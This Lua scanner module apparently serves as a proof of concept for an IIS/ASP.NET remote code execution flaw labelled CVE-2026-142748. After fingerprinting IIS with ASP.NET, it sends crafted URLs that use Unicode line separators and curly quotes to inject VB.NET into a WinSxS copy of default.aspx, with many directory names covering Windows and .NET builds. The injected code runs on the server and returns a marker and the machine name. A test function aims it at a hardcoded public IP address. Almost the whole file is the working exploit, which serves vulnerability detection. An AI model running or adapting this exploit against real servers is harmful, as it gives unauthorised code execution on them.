local log_debug = logger.core_logger_debug
local log_info  = logger.core_logger_info
local log_error = logger.core_logger_error
local log_sui   = logger.core_logger_sui


local function has_iis_and_aspnet(response)
    -- Isolate the HTTP headers block (before the blank line)
    local headers = response:match("^(.-)\r?\n\r?\n") or response
    headers = headers:lower()

    -- Check for IIS marker
    local has_iis = headers:find("\nserver:%s*microsoft%-iis", 1) ~= nil

    -- Check for ASP.NET markers (headers or session/antiforgery cookies)
    local has_aspnet = headers:find("\nx%-powered%-by:[^\r\n]*asp%.net", 1) ~= nil
        or headers:find("\nx%-aspnet%-version:", 1) ~= nil
        or headers:find("\nx%-aspnetmvc%-version:", 1) ~= nil
        or headers:find("\nset%-cookie:[^\r\n]*asp%.net_sessionid=", 1) ~= nil
        or headers:find("\nset%-cookie:[^\r\n]*%.aspnetcore%.", 1) ~= nil
        or headers:find("\nset%-cookie:[^\r\n]*__requestverificationtoken=", 1) ~= nil

    return has_iis and has_aspnet
end

local function probe_target(target, use_tls)
    local sock, err = tcp.connect(target.ip, target.port)
    if not sock then
        return nil, err
    end

    if use_tls then
        local ok, tls_err = sock:start_tls(target.ip, false)
        if not ok then
            sock:close()
            return nil, tls_err
        end
    end

    local request = "GET / HTTP/1.1\r\nHost: " .. target.ip .. "\r\nConnection: close\r\n\r\n"
    local sent, write_err = sock:write(request)
    if not sent then
        sock:close()
        return nil, write_err
    end

    local response, read_err, read_code, partial = sock:read()
    if not response and read_code == "TIMEOUT" then
        response = partial
    end
    sock:close()

    if not response or response == "" then
        return nil, read_err or "empty response"
    end

    if not response:match("^HTTP/%d%.%d %d%d%d") then
        return nil, "no HTTP status line"
    end

    return has_iis_and_aspnet(response)
end

-- Returns: found (bool), is_tls (bool), err (string|nil)
local function detect_iis_aspnet(target, use_tls)
    local found, err

    if use_tls then
        found, err = probe_target(target, true)
        if found ~= nil then
            return found, true, nil
        end
        log_debug("HTTP TLS probe to %s:%d failed: %s; trying plain HTTP", target.ip, target.port, tostring(err))
    end

    found, err = probe_target(target, false)
    if found ~= nil then
        return found, false, nil
    end

    return false, false, err
end





local LS = "%E2%80%A8"  -- U+2028 line separator: ends the #ExternalSource line
local LQ = "%E2%80%9C"  -- U+201C / U+201D open and close VB.NET string literals and are
local RQ = "%E2%80%9D"  -- legal in Windows file names, unlike the ASCII double quote

-- The marker is written in two halves, so a server that only echoes the request
-- URL in an error page can never produce it.
local _WRITE_MARK = {
    "Write(" .. LQ .. "NEMESIIS-R" .. RQ .. ")",
    "Write(" .. LQ .. "CE:" .. RQ .. ")",
}
local _WRITE_HOST = { "Write(System.Environment.MachineName)" }

-- A second channel: the nonce in a response header, for sites and proxies that
-- rewrite the body. The nonce is chosen by this script and appears in the URL, so
-- the header is matched by name and by exact value.
local _HEADER = "X-NemesIIS"

-- VB.NET lines, U+2028-separated, that replace the #ExternalSource file name.
local _UNIVERSAL_BODY = {
    ":" .. RQ .. ",1)",  -- closes #ExternalSource("...",1)
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
}
for _, line in ipairs(_WRITE_MARK) do
    _UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "r." .. line
end
for _, line in ipairs(_WRITE_HOST) do
    _UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "r." .. line
end
_UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] =
    "r.Headers(" .. LQ .. _HEADER .. RQ .. ")=" .. LQ .. "{nonce}" .. RQ
_UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "r.Flush"  -- both markers reach the client before the request is ended
_UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "r.End"
_UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "End%20Sub"
_UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "Sub%20R(__ctrl)"
_UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "%23Const%20P=1"
_UNIVERSAL_BODY[#_UNIVERSAL_BODY + 1] = "%23EndIf"

-- WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
-- DCS-compressed file without a language directive, so ASP.NET compiles it as
-- VB.NET. The directory name depends on the .NET Framework build, the Windows
-- version and the architecture. A 64-bit Windows carries the x86 component as
-- well, so the amd64 and ARM64 names come last, as a fallback.
local WINSXS_DIRS = {
    -- x86. Windows Server 2019 and 2016, in-box .NET Framework
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  -- 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  -- 2016, 4.6.2
    -- Windows Server 2022, in-box .NET Framework 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    -- Windows Server 2025, in-box 4.8.1; Windows 11 LTSC 2024 carries the same component
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    -- Windows 11, in-box 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    -- Offline installers on Windows 10 / Server 2016 and later
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  -- 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  -- 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  -- 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  -- 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  -- 4.6.2
    -- Offline installers on Windows 8.1 / Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  -- 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  -- 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  -- 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  -- 4.6.2
    -- Offline installers on Windows 8 / Server 2012
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  -- 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  -- 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  -- 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  -- 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  -- 4.6.2
    -- amd64, the same builds
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",  -- 2019, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",  -- 2016, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",  -- 2022, 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",  -- 2025, 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  -- Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  -- 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",  -- 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",  -- 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",  -- 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",  -- 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",  -- 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",  -- 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",  -- 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",  -- 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",  -- 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",  -- 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",  -- 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",  -- 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",  -- 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",  -- 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",  -- 4.6.2
    -- ARM64: Windows 11 on ARM64 (in-box 4.8.1) and the 4.8.1 offline installer
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
}

-- File versions of System.Web.dll that carry the fix, from the file lists of the
-- cumulative updates of 2026-12-08. The 4.8 one was also seen on the lab.
local FIXED_BUILDS = { ["4.8.1"] = { 4, 8, 9366, 0 }, ["4.8"] = { 4, 8, 4813, 0 }, ["4.7"] = { 4, 7, 4152, 0 } }

local function path_universal(winsxs_dir, nonce, body)
    body = body or _UNIVERSAL_BODY
    local lines = {}
    for i = 1, #body do
        lines[i] = body[i]:gsub("{nonce}", nonce)
    end
    lines[#lines + 1] = "'"
    return "/(X(A))/" .. table.concat(lines, LS)
        .. string.rep("/...", 8) .. "/Windows/WinSxS/" .. winsxs_dir
        .. "/default.aspx/" .. string.rep("s", 42) .. "/..?" .. string.rep("\\..", 14) .. "?x"
end

local function build_request(host, port, path)
    local hostheader = host
    if port ~= 80 and port ~= 443 then
        hostheader = host .. ":" .. tostring(port)
    end
    return "GET " .. path .. " HTTP/1.1\r\n"
        .. "Host: " .. hostheader .. "\r\n"
        .. "User-Agent: nemesiis-cve-2026-142748-poc\r\n"
        .. "Accept: */*\r\n"
        .. "Connection: close\r\n"
        .. "\r\n"
end

local function send(ip, port, host, tls, request)
    local sock, err = tcp.connect(ip, port)
    if not sock then
        return nil, err or "connect failed"
    end

    if tls then
        -- second argument is verify; the trust store is the one loaded at module init
        local ok, terr = sock:start_tls(host, false)
        if not ok then
            sock:close()
            return nil, terr or "start_tls failed"
        end
    end

    local sent, werr = sock:write(request)
    if not sent then
        sock:close()
        return nil, werr or "write failed"
    end

    local chunks = {}
    while true do
        local chunk, _, code, partial = sock:read()
        if chunk and #chunk > 0 then
            chunks[#chunks + 1] = chunk
        else
            if code == "TIMEOUT" and partial and #partial > 0 then
                chunks[#chunks + 1] = partial
            end
            break
        end
    end
    sock:close()
    return table.concat(chunks)
end

local function dechunk(body)
    local out, rest = {}, body
    while #rest > 0 do
        local nl = rest:find("\r\n", 1, true)
        if not nl then return body end
        local line = rest:sub(1, nl - 1)
        local size = tonumber((line:gsub(";.*$", "")), 16)
        if not size then return body end
        if size == 0 then return table.concat(out) end
        local after = rest:sub(nl + 2)
        out[#out + 1] = after:sub(1, size)
        rest = after:sub(size + 3)
    end
    return table.concat(out)
end

-- What a 400 says about the component that sent it, when its body tells.
local function who_sent_400(body)
    if body:find("Invalid URL", 1, true) then
        return "http.sys, the driver in front of IIS: the URL is not valid for it"
    end
    if #body <= 16 and body:find("Bad Request", 1, true) then
        return "IIS with a bare Bad Request, as the patched build answers"
    end
    if body:find("maxUrlLength", 1, true) then
        return "ASP.NET refused the URL for its length before any page was compiled. The path is not"
            .. " reduced on this site, so this PoC cannot reach a page here"
    end
    if body:find("potentially dangerous Request.Path", 1, true) then
        return "ASP.NET found an invalid character in the path before any page was compiled"
    end
    if body:find("Runtime Error", 1, true) then
        return "an ASP.NET application module that failed on this URL"
    end
    local lowered = body:lower()
    if lowered:find("nginx", 1, true) or lowered:find("tengine", 1, true) then
        return "a web server in front of IIS"
    end
    if #body == 0 then
        return "an empty body, as a cloud front end answers that rejects the URL before the origin"
    end
    return nil
end

-- Places a file version of System.Web.dll against the December 2026 update.
local function describe_build(version)
    local text = "ASP.NET " .. version .. ", read from the error page of /a%22b.aspx:"
    local parts = {}
    for piece in version:gmatch("[^.]+") do
        local n = tonumber(piece)
        if not n then return text .. " a build this PoC does not classify" end
        parts[#parts + 1] = n
    end
    if #parts < 3 then
        return text .. " a build this PoC does not classify"
    end
    for i = #parts + 1, 4 do parts[i] = 0 end
    parts[5] = nil

    local line
    if parts[1] == 4 and parts[2] == 8 and parts[3] >= 9000 then
        line = "4.8.1"
    elseif parts[1] == 4 and parts[2] == 8 then
        line = "4.8"
    elseif parts[1] == 4 and parts[2] == 7 then
        line = "4.7"
    elseif parts[1] == 4 and parts[2] == 6 then
        return text .. " the 4.6 line, affected from 4.6.2. This PoC has no fixed file version for that"
            .. " line: read the installed updates on the server"
    else
        return text .. " a build this PoC does not classify (the affected range is 4.6.2 to 4.8.1)"
    end

    local fixed = FIXED_BUILDS[line]
    local installed = true
    for i = 1, 4 do
        if parts[i] ~= fixed[i] then
            installed = parts[i] > fixed[i]
            break
        end
    end
    if installed then
        return text .. " the December 2026 update for the " .. line .. " line is installed"
    end
    return text .. " before the December 2026 update for the " .. line .. " line"
end

-- The ASP.NET version that a detailed error page shows for a missing page,
-- or nil when the site does not show it.
local function runtime_build(ip, port, host, tls)
    local request = build_request(host, port, "/a%22b.aspx")
    local response, err = send(ip, port, host, tls, request)
    if not response then
        log_debug("nemesiis: runtime_build send failed (%s)", tostring(err))
        return nil
    end
    return response:match("ASP%.NET Version:%s*([%d.]+)")
end

-- Returns true when a marker came back, "ERR" on a transport failure, otherwise the HTTP status code.
local function attempt(ip, port, host, tls, request, nonce, verbose)
    local response, err = send(ip, port, host, tls, request)
    if not response or response == "" then
        return "ERR", err or "empty response"
    end

    local sep = response:find("\r\n\r\n", 1, true)
    local head, body
    if sep then
        head, body = response:sub(1, sep - 1), response:sub(sep + 4)
    else
        head, body = response, ""
    end

    local status = head:match("^([^\r\n]*)") or "NO RESPONSE"
    if head:lower():find("transfer%-encoding: chunked", 1) then
        body = dechunk(body)
    end
    if verbose then
        log_debug("nemesiis: %s", head)
        log_debug("nemesiis: body[%d]: %s", #body, (body:sub(1, 600):gsub("%c", " ")))
    end
    log_debug("nemesiis: status=%s", status)

    local found = body:match("NEMESIIS%-RCE:([^%s<>&\"']+)")
    if found then
        found = found:sub(1, 63)
        log_debug("nemesiis: result=VULNERABLE marker=NEMESIIS-RCE:%s", found)
        log_sui("response:\n%s", response)
        return true
    end

    if nonce and head:lower():find("\nx%-nemesiis:[ \t]*" .. nonce .. "[ \t]*\r?\n") then
        log_debug("nemesiis: result=VULNERABLE header=X-NemesIIS:%s", nonce)
        log_sui("response:\n%s", response)
        return true
    end

    local code = status:match("^%S+%s+(%d%d%d)")
    if not code then
        return "ERR", "no HTTP status line: " .. (status:sub(1, 40):gsub("%c", " "))
    end
    if code == "400" then
        local sender = who_sent_400(body)
        if sender then
            log_debug("nemesiis: 400 from: %s", sender)
        end
    end
    return code
end

local function make_nonce()
    math.randomseed(os.time() + math.floor((os.clock() % 1) * 100000))
    return string.format("%08x", math.random(0, 0x7fffffff))
end


local function portrule(port)
    return port == 80 or port == 443 or port == 5000 or port == 5001
        or port == 8000 or port == 8080 or port == 8081 or port == 8181
        or port == 8443 or port == 8888 or port == 9000 or port == 9443
end


local function action(target)
    local found, is_tls, err = detect_iis_aspnet(target, target.port ~= 80)
    if not found then
        log_debug("nemesiis: %s:%d: not confirmed as IIS with ASP.NET (%s)",
            target.ip, target.port, err or "no markers")
        return
    end
    local ip, port = target.ip, target.port
    local host = target.host or ip
    local tls = is_tls
    local verbose = target.verbose and true or false

    local nonce = target.nonce or make_nonce()
    if not (#nonce == 8 and nonce:match("^[0-9a-f]+$")) then
        log_error("nemesiis: nonce must be 8 lowercase hex digits, got %s", tostring(nonce))
        return nil
    end

    local names = target.winsxs or WINSXS_DIRS
    local batch = target.batch or 8

    -- Each path is its own task, run in waves: enough overlap to hide latency,
    -- few enough connects that the device and the scheduler keep up.
    local vulnerable, rejects, forbidden, dead, stop = false, 0, 0, 0, false
    local last_err
    local i = 1

    while i <= #names and not stop do
        local tasks, outcomes, spawned = {}, {}, 0

        while spawned < batch and i <= #names do
            local idx, name = i, names[i]
            i = i + 1
            spawned = spawned + 1
            local request = build_request(host, port, path_universal(name, nonce))
            local task = tcp.spawn(coroutine.create(function()
                local started = os.time()
                local outcome, err = attempt(ip, port, host, tls, request, nonce, verbose)
                -- recorded by index, so the order survives whatever gather returns
                outcomes[idx] = { name = name, outcome = outcome, err = err, elapsed = os.time() - started }
            end))
            if task then
                tasks[#tasks + 1] = task
            else
                outcomes[idx] = { name = name, err = "spawn failed" }
            end
        end

        if #tasks > 0 then
            tcp.gather(tasks)
        end

        local errored = 0
        for idx = i - spawned, i - 1 do
            local r = outcomes[idx] or { name = names[idx], err = "no result" }
            local outcome = r.outcome
            if outcome == nil then
                -- spawn failed or the task produced nothing: an internal problem, not the network
                log_error("nemesiis: %s: %s", tostring(r.name), tostring(r.err))
            elseif outcome == true then
                vulnerable = true
                stop = true
                break
            elseif outcome == "ERR" then
                -- a transport failure says nothing about the path, so it is summarised per wave
                errored = errored + 1
                last_err = r.err
            else
                log_debug("nemesiis: %s: result=not confirmed", tostring(r.name))
                if outcome == "500" and (r.elapsed or 0) >= 1 then
                    -- A compilation takes a fraction of a second; a module that fails first does not.
                    log_debug("nemesiis: note: 500 after %d s, long enough for a compilation. The page compiled,"
                        .. " but the injected VB.NET did not run: the application may compile pages as C#"
                        .. " (defaultLanguage).", r.elapsed)
                end
                rejects = (outcome == "400") and (rejects + 1) or 0
                forbidden = (outcome == "403") and (forbidden + 1) or 0
                if rejects >= 2 then
                    -- The patched build rejects the request itself, whatever the directory name.
                    -- Two in a row, because a lone 400 did not repeat on every live host.
                    log_debug("nemesiis: stopped: 400 on two names in a row, the remaining names would be"
                        .. " rejected the same way")
                    stop = true
                    break
                end
                if forbidden >= 3 then
                    -- A filter or an access policy refuses the URL shape, whatever the directory name.
                    log_debug("nemesiis: stopped: 403 on three names in a row, the remaining names would be"
                        .. " refused the same way")
                    stop = true
                    break
                end
            end
        end

        if not stop and errored > 0 then
            log_debug("nemesiis: %d of %d requests failed in transport (%s)",
                errored, spawned, tostring(last_err))
            dead = (errored == spawned) and (dead + 1) or 0
            if dead >= 2 then
                log_debug("nemesiis: stopped: two waves in a row failed entirely, the transport is not working")
                stop = true
            end
        elseif not stop then
            dead = 0
        end
    end

    if not vulnerable then
        local version = runtime_build(ip, port, host, tls)
        if version then
            log_debug("nemesiis: runtime build: %s", describe_build(version))
        end
    end

    if vulnerable then
        log_sui("CONFIRMED!!!, the host at %s:%d is vulnerable to CVE-2026-142748.", ip, port)
        return ("NEMESIIS %s:%d :: VULNERABLE"):format(ip, port)
    end
    return ("NEMESIIS %s:%d :: not confirmed"):format(ip, port)
end

function Test()
    action({ip="144.202.69.235", port=80, verbose=true})
end

return { portrule = portrule, action = action }
